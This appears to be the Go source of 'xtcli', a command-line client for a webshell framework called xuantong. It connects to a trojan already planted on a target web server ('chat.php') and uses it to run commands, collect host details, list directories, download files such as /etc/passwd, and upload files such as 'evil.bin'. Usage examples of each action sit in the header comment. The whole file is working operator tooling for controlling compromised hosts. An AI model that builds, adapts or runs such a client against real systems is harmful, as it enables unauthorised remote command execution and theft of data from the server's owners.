// Command xtcli 是 xuantong_webshell 的独立调试客户端。
//
// 它用与节点完全相同的引擎实现去连目标马（不经过 master），适合部署后先验一次：
//
//	xtcli -u http://target/chat.php -k <16位密钥> -info
//	xtcli -u http://target/chat.php -k <16位密钥> -exec "id; hostname"
//	xtcli -u http://target/chat.php -k <16位密钥> -ls /tmp
//	xtcli -u http://target/chat.php -k <16位密钥> -get /etc/passwd:./passwd.txt
//	xtcli -u http://target/chat.php -k <16位密钥> -put ./evil.bin:/tmp/evil.bin
//
// -lang 可省略（按地址后缀推断：php/jsp/aspx/ashx/asp）；-debug 打印线上明文。
package main

import (
	"context"
	"flag"
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
	"xuantong/webshelllistener/engines/xt"
)

func main() {
	url := flag.String("u", "", "马地址")
	key := flag.String("k", "", "16 位线协议密钥")
	lang := flag.String("lang", "", "脚本类型（可空，按地址后缀推断）")
	execCmd := flag.String("exec", "", "执行命令")
	info := flag.Bool("info", false, "拉基础信息")
	ls := flag.String("ls", "", "列目录")
	getSpec := flag.String("get", "", "下载：远端路径:本地路径")
	putSpec := flag.String("put", "", "上传：本地路径:远端路径")
	debug := flag.Bool("debug", false, "打印线上明文（排障）")
	dumpReq := flag.Bool("dump-request", false, "只打印一次对话请求 JSON（不发送）")
	dumpOp := flag.String("op", "ping", "配合 -dump-request：请求操作名")
	var dumpArgs []string
	flag.Func("arg", "配合 -dump-request：请求参数（可重复）", func(s string) error {
		dumpArgs = append(dumpArgs, s)
		return nil
	})
	timeout := flag.Duration("timeout", 25*time.Second, "单次请求超时")
	flag.Parse()

	if *url == "" || *key == "" {
		fmt.Fprintln(os.Stderr, "用法: xtcli -u <马地址> -k <16位密钥> [动作]")
		flag.Usage()
		os.Exit(2)
	}
	if *dumpReq {
		if err := xt.ValidateKey(*key); err != nil {
			die(err)
		}
		var argBytes [][]byte
		for _, a := range dumpArgs {
			argBytes = append(argBytes, []byte(a))
		}
		b, err := xt.BuildRequestJSON(*key, *dumpOp, argBytes...)
		if err != nil {
			die(err)
		}
		os.Stdout.Write(b)
		return
	}
	if *debug {
		os.Setenv("XT_DEBUG", "1")
	}
	eng := xt.New()
	ses, err := eng.Open(context.Background(), &engines.Host{
		Addr: *url,
		Cred: engines.Credentials{Key: *key, Codec: *lang},
	})
	if err != nil {
		fmt.Fprintln(os.Stderr, "连接失败:", err)
		os.Exit(1)
	}
	defer ses.Close()
	ctx, cancel := context.WithTimeout(context.Background(), *timeout)
	defer cancel()

	switch {
	case *execCmd != "":
		out, err := ses.Exec(ctx, *execCmd)
		if err != nil {
			die(err)
		}
		fmt.Print(out)
	case *info:
		m, err := ses.Info(ctx)
		if err != nil {
			die(err)
		}
		for _, k := range []string{"OsInfo", "CurrentUser", "ProcessArch", "CurrentDir", "FileRoot", "LocalIp", "Hostname"} {
			if v, ok := m[k]; ok {
				fmt.Printf("%-14s %s\n", k, v)
			}
		}
	case *ls != "":
		entries, err := ses.ListDir(ctx, *ls)
		if err != nil {
			die(err)
		}
		for _, e := range entries {
			kind := "f"
			if e.IsDir {
				kind = "d"
			}
			fmt.Printf("%s %-10s %12d  %s  %s\n", kind, e.Perm, e.Size, e.Time, e.Name)
		}
	case *getSpec != "":
		remote, local, ok := cutSpec(*getSpec)
		if !ok {
			die(fmt.Errorf("-get 需要 远端路径:本地路径"))
		}
		data, err := ses.ReadFile(ctx, remote)
		if err != nil {
			die(err)
		}
		if err := os.WriteFile(local, data, 0o644); err != nil {
			die(err)
		}
		fmt.Printf("已保存 %s（%d 字节）\n", local, len(data))
	case *putSpec != "":
		local, remote, ok := cutSpec(*putSpec)
		if !ok {
			die(fmt.Errorf("-put 需要 本地路径:远端路径"))
		}
		data, err := os.ReadFile(local)
		if err != nil {
			die(err)
		}
		if err := ses.WriteFile(ctx, remote, data); err != nil {
			die(err)
		}
		fmt.Printf("已写入 %s（%d 字节）\n", remote, len(data))
	default:
		// 只有连接动作：发一个 ping 验证通道
		if _, err := ses.Exec(ctx, "echo XT-OK"); err != nil {
			die(err)
		}
		fmt.Println("通道正常（echo XT-OK 通过）")
	}
}

// cutSpec 用最后一个冒号切分（Windows 盘符 C:\x 会保留）。
func cutSpec(s string) (string, string, bool) {
	i := strings.LastIndex(s, ":")
	if i <= 0 {
		return "", "", false
	}
	return s[:i], s[i+1:], true
}

func die(err error) {
	fmt.Fprintln(os.Stderr, "失败:", err)
	os.Exit(1)
}

var _ = strconv.Itoa
